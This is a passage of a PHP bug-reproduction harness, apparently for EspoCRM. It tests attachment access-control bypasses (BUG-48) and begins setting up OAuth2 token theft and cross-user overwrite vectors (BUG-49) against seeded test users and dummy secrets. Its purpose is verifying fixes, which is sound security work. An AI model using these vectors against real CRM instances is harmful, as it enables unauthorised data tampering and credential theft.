    $adminEmailAddr = 'bug48-admin@example.test';
    $editorEmailAddr = 'bug48-editor@example.test';
    $recipientEmailAddr = 'bug48-recipient@example.test';

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    /** @var Config $config */
    $config = $setupApp->getContainer()->getByClass(Config::class);
    /** @var FileStorageManager $fileStorage */
    $fileStorage = $setupApp->getContainer()->get('fileStorageManager');
    $passwordHash = new PasswordHash($config);

    $restoreConfig = null;
    $adminUserId = null;
    $noEditUserId = null;
    $editorUserId = null;
    $adminScheduledEmailId = null;
    $sendingEmailId = null;
    $ownScheduledDraftId = null;
    $noSmtpDraftId = null;
    /** @var list<string> $createdAttachmentIds */
    $createdAttachmentIds = [];

    $posCtrl1UnboundUpdOk = false;
    $posCtrl2LinkAndRenameOk = false;
    $posCtrl3ChunkFinalizeOk = false;
    $cThrewNoSmtp = false;

    $a1NoEditUpdateReproduced = false;
    $a1ThrewForbidden = false;
    $a2NoEditDeleteReproduced = false;
    $a2ThrewForbidden = false;
    $b1aLinkSendingReproduced = false;
    $b1aThrewForbidden = false;
    $b1bLinkAdminSchedReproduced = false;
    $b1bThrewForbidden = false;
    $b2aLinkUploadingReproduced = false;
    $b2aThrewForbidden = false;
    $b2bChunkBoundReproduced = false;
    $b2bThrewForbidden = false;
    $b3aUpdateSendingAttReproduced = false;
    $b3aThrewForbidden = false;
    $b3bImmutableMutatedReproduced = false;
    $b3bThrewForbidden = false;
    $b3bAfterState = [];
    $cStatusAfterNoSmtp = null;
    $cStuckInSendingReproduced = false;

    /**
     * Fetch a fresh raw row for an Attachment (including soft-deleted rows) directly from MariaDB.
     *
     * @return ?array<string, mixed>
     */
    $fetchRawAttachment = static function (string $attId) use ($em): ?array {
        $q = $em->getQueryBuilder()
            ->select(['id', 'name', 'type', 'field', 'role', 'global', 'isBeingUploaded', 'parentType', 'parentId', 'deleted'])
            ->from(Attachment::ENTITY_TYPE)
            ->where(['id' => $attId])
            ->withDeleted()
            ->build();
        $row = $em->getQueryExecutor()->execute($q)->fetch(\PDO::FETCH_ASSOC);

        if (!is_array($row)) {
            return null;
        }

        /** @var array<string, mixed> $row */
        return $row;
    };

    try {
        $restoreConfig = reproSetTempConfig($setupApp, [
            'outboundEmailIsShared' => false,
        ]);

        /** @var User $adminUser */
        $adminUser = $em->createEntity(User::ENTITY_TYPE, [
            User::FIELD_USER_NAME => $adminUserName,
            'firstName' => 'Bug48',
            'lastName' => 'Admin',
            User::FIELD_PASSWORD => $passwordHash->hash($password),
            User::FIELD_TYPE => User::TYPE_ADMIN,
            User::FIELD_IS_ACTIVE => true,
            'emailAddress' => $adminEmailAddr,
        ]);
        $adminUserId = $adminUser->getId();

        $noEditUser = reproCreateRegularUserWithRole(
            $setupApp,
            $noEditUserName,
            $password,
            [
                Email::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_NO,
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_EDIT => Table::LEVEL_NO,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
            ],
        );
        $noEditUserId = $noEditUser->getId();

        $editorUser = reproCreateRegularUserWithRole(
            $setupApp,
            $editorUserName,
            $password,
            [
                Email::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_NO,
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_EDIT => Table::LEVEL_ALL,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
            ],
        );
        $editorUser->set('emailAddress', $editorEmailAddr);
        $em->saveEntity($editorUser);
        $setupApp->getInjectableFactory()->create(AclCacheClearer::class)->clearForUser($editorUser);
        $editorUserId = $editorUser->getId();

        $futureSendAt = gmdate('Y-m-d H:i:s', time() + 3600);

        $adminScheduledEmail = $em->createEntity(Email::ENTITY_TYPE, [
            'name' => 'BUG48 Admin Scheduled Draft',
            'status' => Email::STATUS_DRAFT,
            'from' => $adminEmailAddr,
            'to' => $recipientEmailAddr,
            'sendAt' => $futureSendAt,
        ], [SaveOption::CREATED_BY_ID => $adminUserId]);
        $adminScheduledEmailId = $adminScheduledEmail->getId();

        $sendingEmail = $em->createEntity(Email::ENTITY_TYPE, [
            'name' => 'BUG48 In-Flight Sending Email',
            'status' => Email::STATUS_SENDING,
            'from' => $editorEmailAddr,
            'to' => $recipientEmailAddr,
        ], [SaveOption::CREATED_BY_ID => $editorUserId]);
        $sendingEmailId = $sendingEmail->getId();

        $ownScheduledDraft = $em->createEntity(Email::ENTITY_TYPE, [
            'name' => 'BUG48 Editor Own Scheduled Draft',
            'status' => Email::STATUS_DRAFT,
            'from' => $editorEmailAddr,
            'to' => $recipientEmailAddr,
            'sendAt' => $futureSendAt,
        ], [SaveOption::CREATED_BY_ID => $editorUserId]);
        $ownScheduledDraftId = $ownScheduledDraft->getId();

        $noSmtpDraft = $em->createEntity(Email::ENTITY_TYPE, [
            'name' => 'BUG48 NoSmtp Draft',
            'status' => Email::STATUS_DRAFT,
            'from' => $editorEmailAddr,
            'to' => $recipientEmailAddr,
        ], [SaveOption::CREATED_BY_ID => $editorUserId]);
        $noSmtpDraftId = $noSmtpDraft->getId();

        /**
         * @param array<string, mixed> $attrs
         */
        $createAtt = static function (array $attrs, string $creatorId) use ($em, &$createdAttachmentIds): string {
            $base = [
                'type' => 'text/plain',
                'size' => 4,
                'role' => Attachment::ROLE_ATTACHMENT,
                'storage' => EspoUploadDir::NAME,
                'isBeingUploaded' => false,
                'global' => false,
            ];
            $att = $em->createEntity(
                Attachment::ENTITY_TYPE,
                array_merge($base, $attrs),
                [SaveOption::CREATED_BY_ID => $creatorId],
            );
            $attId = $att->getId();
            $createdAttachmentIds[] = $attId;

            return $attId;
        };

        $noEditUnboundAttId = $createAtt(['name' => 'unbound-init.txt'], $noEditUserId);
        $noEditBoundUpdAttId = $createAtt([
            'name' => 'bound-upd-init.txt',
            'parentType' => Email::ENTITY_TYPE,
            'parentId' => $adminScheduledEmailId,
            'field' => 'attachments',
        ], $noEditUserId);
        $noEditBoundDelAttId = $createAtt([
            'name' => 'bound-del-init.txt',
            'parentType' => Email::ENTITY_TYPE,
            'parentId' => $adminScheduledEmailId,
            'field' => 'attachments',
        ], $noEditUserId);

        $posCtrlAttId = $createAtt([
            'name' => 'ctrl-init.txt',
            'field' => 'attachments',
        ], $editorUserId);
        $posChunkAttId = $createAtt([
            'name' => 'pos-chunk.txt',
            'size' => 5,
            'isBeingUploaded' => true,
        ], $editorUserId);
        $validAttForSendingId = $createAtt(['name' => 'valid-sending.txt'], $editorUserId);
        $validAttForSchedId = $createAtt(['name' => 'valid-sched.txt'], $editorUserId);
        $uploadingAttId = $createAtt([
            'name' => 'uploading-att.txt',
            'size' => 100,
            'isBeingUploaded' => true,
        ], $editorUserId);
        $boundChunkAttId = $createAtt([
            'name' => 'bound-chunk.txt',
            'size' => 100,
            'parentType' => Email::ENTITY_TYPE,
            'parentId' => $ownScheduledDraftId,
            'field' => 'attachments',
            'isBeingUploaded' => true,
        ], $editorUserId);
        $sendingBoundAttId = $createAtt([
            'name' => 'sending-bound.txt',
            'parentType' => Email::ENTITY_TYPE,
            'parentId' => $sendingEmailId,
            'field' => 'attachments',
        ], $editorUserId);

        $noEditApp = reproBootAuthenticatedApp($applicationParams, $noEditUserName, $password);
        /** @var ServiceContainer $noEditServices */
        $noEditServices = $noEditApp->getContainer()->get('recordServiceContainer');
        $noEditAttSvc = $noEditServices->get(Attachment::ENTITY_TYPE);

        $editorApp = reproBootAuthenticatedApp($applicationParams, $editorUserName, $password);
        /** @var ServiceContainer $editorServices */
        $editorServices = $editorApp->getContainer()->get('recordServiceContainer');
        $editorEmailSvc = $editorServices->get(Email::ENTITY_TYPE);
        $editorAttSvc = $editorServices->get(Attachment::ENTITY_TYPE);
        /** @var AttachmentUploadService $editorUploadSvc */
        $editorUploadSvc = $editorApp->getInjectableFactory()->create(AttachmentUploadService::class);

        // --- Positive Control 1: $noEditUser updates own unbound Attachment ---
        try {
            $noEditAttSvc->update(
                $noEditUnboundAttId,
                (object) ['name' => 'unbound-ok.txt'],
                UpdateParams::create(),
            );
            $row1 = $fetchRawAttachment($noEditUnboundAttId);
            $posCtrl1UnboundUpdOk = $row1 !== null && ($row1['name'] ?? null) === 'unbound-ok.txt';
        } catch (Throwable) {
            $posCtrl1UnboundUpdOk = false;
        }

        // --- Positive Control 2: $editorUser links $posCtrlAtt to $ownScheduledDraft and renames it ---
        try {
            $editorEmailSvc->link($ownScheduledDraftId, 'attachments', $posCtrlAttId);
            $editorAttSvc->update(
                $posCtrlAttId,
                (object) ['name' => 'ctrl-renamed.txt'],
                UpdateParams::create(),
            );
            $row2 = $fetchRawAttachment($posCtrlAttId);
            $posCtrl2LinkAndRenameOk = $row2 !== null
                && ($row2['parentType'] ?? null) === Email::ENTITY_TYPE
                && ($row2['parentId'] ?? null) === $ownScheduledDraftId
                && ($row2['name'] ?? null) === 'ctrl-renamed.txt';
        } catch (Throwable) {
            $posCtrl2LinkAndRenameOk = false;
        }

        // --- Positive Control 3: $editorUser uploads chunk to unbound $posChunkAtt -> finalized ---
        try {
            $editorUploadSvc->uploadChunk(
                $posChunkAttId,
                'data:text/plain;base64,' . base64_encode('hello'),
            );
            $row3 = $fetchRawAttachment($posChunkAttId);
            $posCtrl3ChunkFinalizeOk = $row3 !== null && !(bool) ($row3['isBeingUploaded'] ?? true);
        } catch (Throwable) {
            $posCtrl3ChunkFinalizeOk = false;
        }

        // --- Vector A1: $noEditUser updates Attachment bound to $adminScheduledEmail ---
        try {
            $noEditAttSvc->update(
                $noEditBoundUpdAttId,
                (object) ['name' => 'tampered-by-noedit.txt'],
                UpdateParams::create(),
            );
        } catch (Forbidden) {
            $a1ThrewForbidden = true;
        }
        $a1Row = $fetchRawAttachment($noEditBoundUpdAttId);
        $a1NoEditUpdateReproduced = !$a1ThrewForbidden
            || ($a1Row !== null && ($a1Row['name'] ?? null) === 'tampered-by-noedit.txt');

        // --- Vector A2: $noEditUser deletes Attachment bound to $adminScheduledEmail ---
        try {
            $noEditAttSvc->delete($noEditBoundDelAttId, DeleteParams::create());
        } catch (Forbidden) {
            $a2ThrewForbidden = true;
        }
        $a2Row = $fetchRawAttachment($noEditBoundDelAttId);
        $a2NoEditDeleteReproduced = !$a2ThrewForbidden
            || ($a2Row !== null && (bool) ($a2Row['deleted'] ?? false));

        // --- Vector B1a: $editorUser links Attachment to Sending Email ---
        try {
            $editorEmailSvc->link($sendingEmailId, 'attachments', $validAttForSendingId);
        } catch (Forbidden) {
            $b1aThrewForbidden = true;
        }
        $b1aRow = $fetchRawAttachment($validAttForSendingId);
        $b1aLinkSendingReproduced = !$b1aThrewForbidden
            || ($b1aRow !== null && ($b1aRow['parentId'] ?? null) === $sendingEmailId);

        // --- Vector B1b: $editorUser links Attachment to $adminScheduledEmail (disallowed from) ---
        try {
            $editorEmailSvc->link($adminScheduledEmailId, 'attachments', $validAttForSchedId);
        } catch (Forbidden) {
            $b1bThrewForbidden = true;
        }
        $b1bRow = $fetchRawAttachment($validAttForSchedId);
        $b1bLinkAdminSchedReproduced = !$b1bThrewForbidden
            || ($b1bRow !== null && ($b1bRow['parentId'] ?? null) === $adminScheduledEmailId);

        // --- Vector B2a: $editorUser links isBeingUploaded=true Attachment to $ownScheduledDraft ---
        try {
            $editorEmailSvc->link($ownScheduledDraftId, 'attachments', $uploadingAttId);
        } catch (Forbidden) {
            $b2aThrewForbidden = true;
        }
        $b2aRow = $fetchRawAttachment($uploadingAttId);
        $b2aLinkUploadingReproduced = !$b2aThrewForbidden
            || ($b2aRow !== null && ($b2aRow['parentId'] ?? null) === $ownScheduledDraftId);

        // --- Vector B2b: $editorUser uploads chunk to already-bound Attachment ---
        try {
            $editorUploadSvc->uploadChunk(
                $boundChunkAttId,
                'data:text/plain;base64,' . base64_encode('chunk'),
            );
        } catch (Forbidden) {
            $b2bThrewForbidden = true;
        }
        /** @var ?Attachment $boundAttAfter */
        $boundAttAfter = $em->getRDBRepositoryByClass(Attachment::class)->getById($boundChunkAttId);
        $b2bDiskBytes = ($boundAttAfter instanceof Attachment && $fileStorage->exists($boundAttAfter))
            ? strlen($fileStorage->getContents($boundAttAfter))
            : 0;
        $b2bChunkBoundReproduced = !$b2bThrewForbidden || $b2bDiskBytes > 0;

        // --- Vector B3a: $editorUser updates Attachment bound to Sending Email ---
        try {
            $editorAttSvc->update(
                $sendingBoundAttId,
                (object) ['name' => 'sending-tampered.txt'],
                UpdateParams::create(),
            );
        } catch (Forbidden) {
            $b3aThrewForbidden = true;
        }
        $b3aRow = $fetchRawAttachment($sendingBoundAttId);
        $b3aUpdateSendingAttReproduced = !$b3aThrewForbidden
            || ($b3aRow !== null && ($b3aRow['name'] ?? null) === 'sending-tampered.txt');

        // --- Vector B3b: $editorUser mutates immutable Attachment fields ---
        try {
            $editorAttSvc->update(
                $posCtrlAttId,
                (object) [
                    'name' => 'ctrl-renamed-2.txt',
                    'type' => 'text/html',
                    'field' => 'tamperedField',
                    'role' => Attachment::ROLE_EXPORT_FILE,
                    'global' => true,
                ],
                UpdateParams::create(),
            );
        } catch (Forbidden) {
            $b3bThrewForbidden = true;
        }
        $b3bRow = $fetchRawAttachment($posCtrlAttId);
        $b3bType = $b3bRow !== null && is_string($b3bRow['type'] ?? null) ? $b3bRow['type'] : null;
        $b3bField = $b3bRow !== null && is_string($b3bRow['field'] ?? null) ? $b3bRow['field'] : null;
        $b3bRole = $b3bRow !== null && is_string($b3bRow['role'] ?? null) ? $b3bRow['role'] : null;
        $b3bGlobal = $b3bRow !== null && (bool) ($b3bRow['global'] ?? false);
        $b3bAfterState = [
            'name' => $b3bRow['name'] ?? null,
            'type' => $b3bType,
            'field' => $b3bField,
            'role' => $b3bRole,
            'global' => $b3bGlobal,
        ];
        $b3bImmutableMutatedReproduced = $b3bType !== 'text/plain'
            || $b3bField !== 'attachments'
            || $b3bRole !== Attachment::ROLE_ATTACHMENT
            || $b3bGlobal !== false;

        // --- Vector C (+ Positive Control 4): Email update to Sending without SMTP throws NoSmtp ---
        try {
            $editorEmailSvc->update(
                $noSmtpDraftId,
                (object) ['status' => Email::STATUS_SENDING],
                UpdateParams::create(),
            );
        } catch (NoSmtp) {
            $cThrewNoSmtp = true;
        }

        $cQuery = $em->getQueryBuilder()
            ->select(['status'])
            ->from(Email::ENTITY_TYPE)
            ->where(['id' => $noSmtpDraftId])
            ->build();
        $cRawStatus = $em->getQueryExecutor()->execute($cQuery)->fetchColumn();
        $cStatusAfterNoSmtp = is_string($cRawStatus) ? $cRawStatus : null;
        $cStuckInSendingReproduced = $cStatusAfterNoSmtp !== Email::STATUS_DRAFT;
    } finally {
        reproRunCleanupSteps(
            static function () use ($restoreConfig): void {
                if ($restoreConfig !== null) {
                    $restoreConfig();
                }
            },
            static function () use ($em, $fileStorage, $createdAttachmentIds): void {
                foreach ($createdAttachmentIds as $attId) {
                    $attQuery = $em->getQueryBuilder()
                        ->select()
                        ->from(Attachment::ENTITY_TYPE)
                        ->where(['id' => $attId])
                        ->withDeleted()
                        ->build();
                    $att = $em->getRDBRepositoryByClass(Attachment::class)
                        ->clone($attQuery)
                        ->findOne();
                    if ($att instanceof Attachment) {
                        if (!$att->get('deleted')) {
                            $em->removeEntity($att);
                        }
                        if ($fileStorage->exists($att)) {
                            $fileStorage->unlink($att);
                        }
                    }
                }
            },
            static function () use (
                $em,
                $adminScheduledEmailId,
                $sendingEmailId,
                $ownScheduledDraftId,
                $noSmtpDraftId,
            ): void {
                foreach ([$adminScheduledEmailId, $sendingEmailId, $ownScheduledDraftId, $noSmtpDraftId] as $eid) {
                    if ($eid === null) {
                        continue;
                    }
                    $e = $em->getEntityById(Email::ENTITY_TYPE, $eid);
                    if ($e !== null) {
                        $em->removeEntity($e);
                    }
                }
            },
            static function () use ($em, $adminUserId, $noEditUserId, $editorUserId): void {
                foreach ([$adminUserId, $noEditUserId, $editorUserId] as $uid) {
                    if ($uid === null) {
                        continue;
                    }
                    $u = $em->getEntityById(User::ENTITY_TYPE, $uid);
                    if ($u !== null) {
                        $em->removeEntity($u);
                    }
                }
            },
            static function () use ($em, $noEditUserName, $editorUserName): void {
                foreach ([$noEditUserName . '_role', $editorUserName . '_role'] as $roleName) {
                    $r = $em->getRDBRepositoryByClass(Role::class)
                        ->where(['name' => $roleName])
                        ->findOne();
                    if ($r !== null) {
                        $em->removeEntity($r);
                    }
                }
            },
        );
    }

    $allPosCtrlsOk = $posCtrl1UnboundUpdOk
        && $posCtrl2LinkAndRenameOk
        && $posCtrl3ChunkFinalizeOk
        && $cThrewNoSmtp;

    $anyReproduced = $a1NoEditUpdateReproduced
        || $a2NoEditDeleteReproduced
        || $b1aLinkSendingReproduced
        || $b1bLinkAdminSchedReproduced
        || $b2aLinkUploadingReproduced
        || $b2bChunkBoundReproduced
        || $b3aUpdateSendingAttReproduced
        || $b3bImmutableMutatedReproduced
        || $cStuckInSendingReproduced;

    if (!$allPosCtrlsOk) {
        $status = 'ERROR';
    } elseif ($anyReproduced) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_48_ID,
        'status' => $status,
        'expected' => 'Unbound attachment update, own scheduled draft attachment link+rename, unbound chunk finalization, '
            . 'and NoSmtp exception all succeed (positive controls); direct bound attachment update/delete by non-editor, '
            . 'linking onto Sending or unauthorized scheduled Draft emails, linking isBeingUploaded attachments, chunking '
            . 'bound attachments, updating Sending-bound attachments, mutating immutable attachment metadata, and leaving '
            . 'an Email stuck in Sending after NoSmtp must all be blocked/reverted.',
        'actual' => sprintf(
            'ctrls(unboundUpd=%s, linkRename=%s, chunkFin=%s, noSmtp=%s); '
            . 'A1=%s A2=%s B1a=%s B1b=%s B2a=%s B2b=%s B3a=%s B3b=%s C_status=%s(stuck=%s).',
            $posCtrl1UnboundUpdOk ? 'YES' : 'NO',
            $posCtrl2LinkAndRenameOk ? 'YES' : 'NO',
            $posCtrl3ChunkFinalizeOk ? 'YES' : 'NO',
            $cThrewNoSmtp ? 'YES' : 'NO',
            $a1NoEditUpdateReproduced ? 'REPRO' : 'BLOCKED',
            $a2NoEditDeleteReproduced ? 'REPRO' : 'BLOCKED',
            $b1aLinkSendingReproduced ? 'REPRO' : 'BLOCKED',
            $b1bLinkAdminSchedReproduced ? 'REPRO' : 'BLOCKED',
            $b2aLinkUploadingReproduced ? 'REPRO' : 'BLOCKED',
            $b2bChunkBoundReproduced ? 'REPRO' : 'BLOCKED',
            $b3aUpdateSendingAttReproduced ? 'REPRO' : 'BLOCKED',
            $b3bImmutableMutatedReproduced ? 'REPRO' : 'BLOCKED',
            $cStatusAfterNoSmtp ?? 'null',
            $cStuckInSendingReproduced ? 'YES' : 'NO',
        ),
        'evidence' => [
            'posCtrl1UnboundUpdOk' => $posCtrl1UnboundUpdOk,
            'posCtrl2LinkAndRenameOk' => $posCtrl2LinkAndRenameOk,
            'posCtrl3ChunkFinalizeOk' => $posCtrl3ChunkFinalizeOk,
            'cThrewNoSmtp' => $cThrewNoSmtp,
            'a1ThrewForbidden' => $a1ThrewForbidden,
            'a1NoEditUpdateReproduced' => $a1NoEditUpdateReproduced,
            'a2ThrewForbidden' => $a2ThrewForbidden,
            'a2NoEditDeleteReproduced' => $a2NoEditDeleteReproduced,
            'b1aThrewForbidden' => $b1aThrewForbidden,
            'b1aLinkSendingReproduced' => $b1aLinkSendingReproduced,
            'b1bThrewForbidden' => $b1bThrewForbidden,
            'b1bLinkAdminSchedReproduced' => $b1bLinkAdminSchedReproduced,
            'b2aThrewForbidden' => $b2aThrewForbidden,
            'b2aLinkUploadingReproduced' => $b2aLinkUploadingReproduced,
            'b2bThrewForbidden' => $b2bThrewForbidden,
            'b2bChunkBoundReproduced' => $b2bChunkBoundReproduced,
            'b3aThrewForbidden' => $b3aThrewForbidden,
            'b3aUpdateSendingAttReproduced' => $b3aUpdateSendingAttReproduced,
            'b3bThrewForbidden' => $b3bThrewForbidden,
            'b3bAfterState' => $b3bAfterState,
            'b3bImmutableMutatedReproduced' => $b3bImmutableMutatedReproduced,
            'cStatusAfterNoSmtp' => $cStatusAfterNoSmtp,
            'cStuckInSendingReproduced' => $cStuckInSendingReproduced,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-49:
 *   ExternalAccount & Integration ACL bypass, cross-user body-id overwrite, and OAuth2/password token theft:
 *   - Vector A0: Own `PUT /ExternalAccount/{attackerEaId}` echoes secret `accessToken`/`refreshToken` in response.
 *   - Vector B1: `POST /ExternalAccount/action/getDuplicateAttributes` steals Super-Admin OAuth2 tokens.
 *   - Vector B3: `Export\Service::process('ExternalAccount')` dumps CSV containing Super-Admin OAuth2 tokens.
 *   - Vector C1a/C1b: `EmailTemplate\Processor::process()` / `Htmlizer` leaks `ExternalAccount` OAuth2 tokens (C1a)
 *     and `Integration` `GoogleReCaptcha.secretKey` (C1b) via flattened `data` JSON.
 *   - Vector A1: `PUT /ExternalAccount/{attackerEaId}` with body `id => superAdminEaId, enabled => false` wipes
 *     Super-Admin's ExternalAccount row.
 *   - Vector B2: Unprotected `RecordBase` / `Services\ExternalAccount` paths (`patchActionUpdate`,
 *     `Services\ExternalAccount::update()`, `deleteActionDelete()`) mutate/delete victim's ExternalAccount row.
 *   - Vector C2: `DataPrivacy\Erasor::erase('ExternalAccount', $attackerEaId, ['isLocked'])` unlocks ExternalAccount.
 *   - Vector C3: `Services\Integration::update('GoogleMaps', ['id' => 'GoogleReCaptcha', 'enabled' => true])`
 *     mutates `GoogleReCaptcha` via mismatched body `id`.
 *
 * @return array<string, mixed>
 */
function runBug49ExternalAccountIntegrationAclAndTokenTheft(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_49_ID];
    $password = 'Bug49Pass123!';
    $superAdminUserName = 'repro_bug49_superadmin';
    $victimUserName = 'repro_bug49_victim';
    $attackerUserName = 'repro_bug49_attacker';

    $superAccessToken = 'bug49-super-access-tok-9911';
    $superRefreshToken = 'bug49-super-refresh-tok-9922';
    $victimAccessToken = 'bug49-victim-access-tok-8811';
    $victimRefreshToken = 'bug49-victim-refresh-tok-8822';
    $attackerAccessToken = 'bug49-attacker-access-tok-7711';
    $attackerRefreshToken = 'bug49-attacker-refresh-tok-7722';
    $recaptchaSiteKey = 'bug49-site-key';
    $recaptchaSecretKey = 'bug49-recaptcha-secret-xyz';

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    /** @var Config $rootConfig */
    $rootConfig = $setupApp->getContainer()->getByClass(Config::class);
    /** @var Metadata $rootMetadata */
    $rootMetadata = $setupApp->getContainer()->getByClass(Metadata::class);
    /** @var DataManager $rootDataManager */
    $rootDataManager = $setupApp->getContainer()->getByClass(DataManager::class);
    /** @var FileStorageManager $fileStorage */
    $fileStorage = $setupApp->getContainer()->get('fileStorageManager');
    $passwordHash = new PasswordHash($rootConfig);

    $googleMetaPath = 'custom/Espo/Custom/Resources/metadata/integrations/Google.json';
    $googleMetaExisted = is_file($googleMetaPath);
    $googleMetaOriginalBytes = $googleMetaExisted ? file_get_contents($googleMetaPath) : null;

    $hadConfigIntegrations = $rootConfig->has('integrations');
    $origConfigIntegrations = $rootConfig->get('integrations');

    /** @var array<string, ?array{enabled: mixed, data: mixed, deleted: mixed}> $origIntegrationRows */
    $origIntegrationRows = [];
    foreach (['GoogleReCaptcha', 'GoogleMaps'] as $intId) {
        $q = $em->getQueryBuilder()
            ->select(['id', 'enabled', 'data', 'deleted'])
            ->from(Integration::ENTITY_TYPE)
            ->where(['id' => $intId])
            ->withDeleted()
            ->build();
        $row = $em->getQueryExecutor()->execute($q)->fetch(\PDO::FETCH_ASSOC);
        if (is_array($row)) {
            $origIntegrationRows[$intId] = [
                'enabled' => $row['enabled'] ?? 0,
                'data' => $row['data'] ?? null,
                'deleted' => $row['deleted'] ?? 0,
            ];
        } else {
            $origIntegrationRows[$intId] = null;
        }
    }

    $superAdminId = null;
    $victimId = null;
    $attackerId = null;
    $superAdminEaId = null;
    $victimEaId = null;
    $attackerEaId = null;
    $posAccountId = null;
    $secretTplId = null;
    $exportAttachmentId = null;
    $intExportAttachmentId = null;

    $posCtrl1OwnUpdateOk = false;
    $a0OwnResponseLeakedToken = false;
    $posCtrl2IntReadOk = false;
    $posCtrl3EmailTplOk = false;
    $posCtrl4DataPrivacyOk = false;

    $b1DupThrewForbidden = false;
    $b1DupLeakedToken = false;
    $b3ExportThrewForbidden = false;
    $b3ExportLeakedToken = false;
    $b3IntExportThrewForbidden = false;
    $b3IntExportLeakedSecret = false;
    $c1aTplEaLeakedToken = false;
    $c1bTplIntLeakedSecret = false;
    $a1BodyIdThrewForbidden = false;
    $a1SuperAdminWiped = false;
    $b2PatchThrewForbidden = false;
    $b2PatchMutatedVictim = false;
    $b2RecordSvcUpdThrewForbidden = false;
    $b2RecordSvcUpdMutatedVictim = false;
    $b2DeleteThrewForbidden = false;
    $b2DeleteVictimDeleted = false;
    $c2EraseThrewForbidden = false;
    $c2UnlockedAttackerEa = false;
    $c2EraseDataThrewForbidden = false;
    $c2WipedAttackerData = false;
    $c3IntBodyIdThrewForbidden = false;
    $c3ReCaptchaMutated = false;

    /**
     * @return ?array<string, mixed>
     */
    $fetchRawEa = static function (string $eaId) use ($em): ?array {
        $q = $em->getQueryBuilder()
            ->select(['id', 'enabled', 'isLocked', 'data', 'deleted'])
            ->from(ExternalAccount::ENTITY_TYPE)
            ->where(['id' => $eaId])
            ->withDeleted()
            ->build();
        $row = $em->getQueryExecutor()->execute($q)->fetch(\PDO::FETCH_ASSOC);

        if (!is_array($row)) {
            return null;
        }

        /** @var array<string, mixed> $row */
        return $row;
    };

    try {
        // Enable Google user accounts in metadata for both HEAD and patched refs.
        $rootMetadata->set('integrations', 'Google', ['allowUserAccounts' => true]);
        $rootMetadata->save();
        $rootDataManager->clearCache();
        $rootMetadata->init();

        /** @var User $superAdmin */
        $superAdmin = $em->createEntity(User::ENTITY_TYPE, [
            User::FIELD_USER_NAME => $superAdminUserName,
            'firstName' => 'Bug49',
            'lastName' => 'SuperAdmin',
            User::FIELD_PASSWORD => $passwordHash->hash($password),
            User::FIELD_TYPE => User::TYPE_SUPER_ADMIN,
            User::FIELD_IS_ACTIVE => true,
        ]);
        $superAdminId = $superAdmin->getId();

        $victim = reproCreateRegularUserWithRole(
            $setupApp,
            $victimUserName,
            $password,
            [
                ExternalAccount::ENTITY_TYPE => true,
            ],
        );
        $victimId = $victim->getId();

        $attacker = reproCreateRegularUserWithRole(
            $setupApp,
            $attackerUserName,
            $password,
            [
                ExternalAccount::ENTITY_TYPE => true,
                Account::ENTITY_TYPE => [
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_EDIT => Table::LEVEL_ALL,
                    Table::ACTION_CREATE => Table::LEVEL_NO,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
                EmailTemplate::ENTITY_TYPE => [
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_CREATE => Table::LEVEL_NO,
                    Table::ACTION_EDIT => Table::LEVEL_NO,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
            ],
            [
                'exportPermission' => Table::LEVEL_YES,
                'dataPrivacyPermission' => Table::LEVEL_YES,
            ],
        );
        $attackerId = $attacker->getId();

        // Seed ExternalAccount rows for superAdmin, victim, and attacker.
        $superAdminEaId = 'Google__' . $superAdminId;
        $victimEaId = 'Google__' . $victimId;
        $attackerEaId = 'Google__' . $attackerId;

        $seedEa = static function (string $eaId, string $accTok, string $refTok, bool $isLocked) use ($em): void {
            /** @var ?ExternalAccount $ea */
            $ea = $em->getRDBRepositoryByClass(ExternalAccount::class)->getById($eaId);
            if (!$ea instanceof ExternalAccount) {
                throw new RuntimeException("BUG-49 setup failed: could not initialize ExternalAccount '{$eaId}'.");
            }
            $ea->set([
                'id' => $eaId,
                'enabled' => true,
                'isLocked' => $isLocked,
                'data' => (object) [
                    'accessToken' => $accTok,
                    'refreshToken' => $refTok,
                ],
            ]);
            $em->saveEntity($ea);
        };

        $seedEa($superAdminEaId, $superAccessToken, $superRefreshToken, false);
        $seedEa($victimEaId, $victimAccessToken, $victimRefreshToken, false);
        $seedEa($attackerEaId, $attackerAccessToken, $attackerRefreshToken, true);

        // Seed Integration rows GoogleReCaptcha & GoogleMaps.
        /** @var ?Integration $recaptchaInt */
        $recaptchaInt = $em->getRDBRepositoryByClass(Integration::class)->getById('GoogleReCaptcha');
        if (!$recaptchaInt instanceof Integration) {
            throw new RuntimeException('BUG-49 setup failed: could not initialize Integration GoogleReCaptcha.');
        }
        $recaptchaInt->set([
            'id' => 'GoogleReCaptcha',
            'enabled' => false,
            'siteKey' => $recaptchaSiteKey,
            'secretKey' => $recaptchaSecretKey,
        ]);
        $em->saveEntity($recaptchaInt);

        /** @var ?Integration $mapsInt */
        $mapsInt = $em->getRDBRepositoryByClass(Integration::class)->getById('GoogleMaps');
        if (!$mapsInt instanceof Integration) {
            throw new RuntimeException('BUG-49 setup failed: could not initialize Integration GoogleMaps.');
        }
        $mapsInt->set([
            'id' => 'GoogleMaps',
            'enabled' => false,
            'apiKey' => 'bug49-maps-key',
        ]);
        $em->saveEntity($mapsInt);

        $posAccount = $em->createEntity(Account::ENTITY_TYPE, [
            'name' => 'BUG49 Positive Account',
            'description' => 'BUG49 erasable description',
        ]);
        $posAccountId = $posAccount->getId();

        /** @var EmailTemplate $secretTpl */
        $secretTpl = $em->createEntity(EmailTemplate::ENTITY_TYPE, [
            'name' => 'BUG49 Secret Render Template',
            'subject' => 'Subj {{name}}',
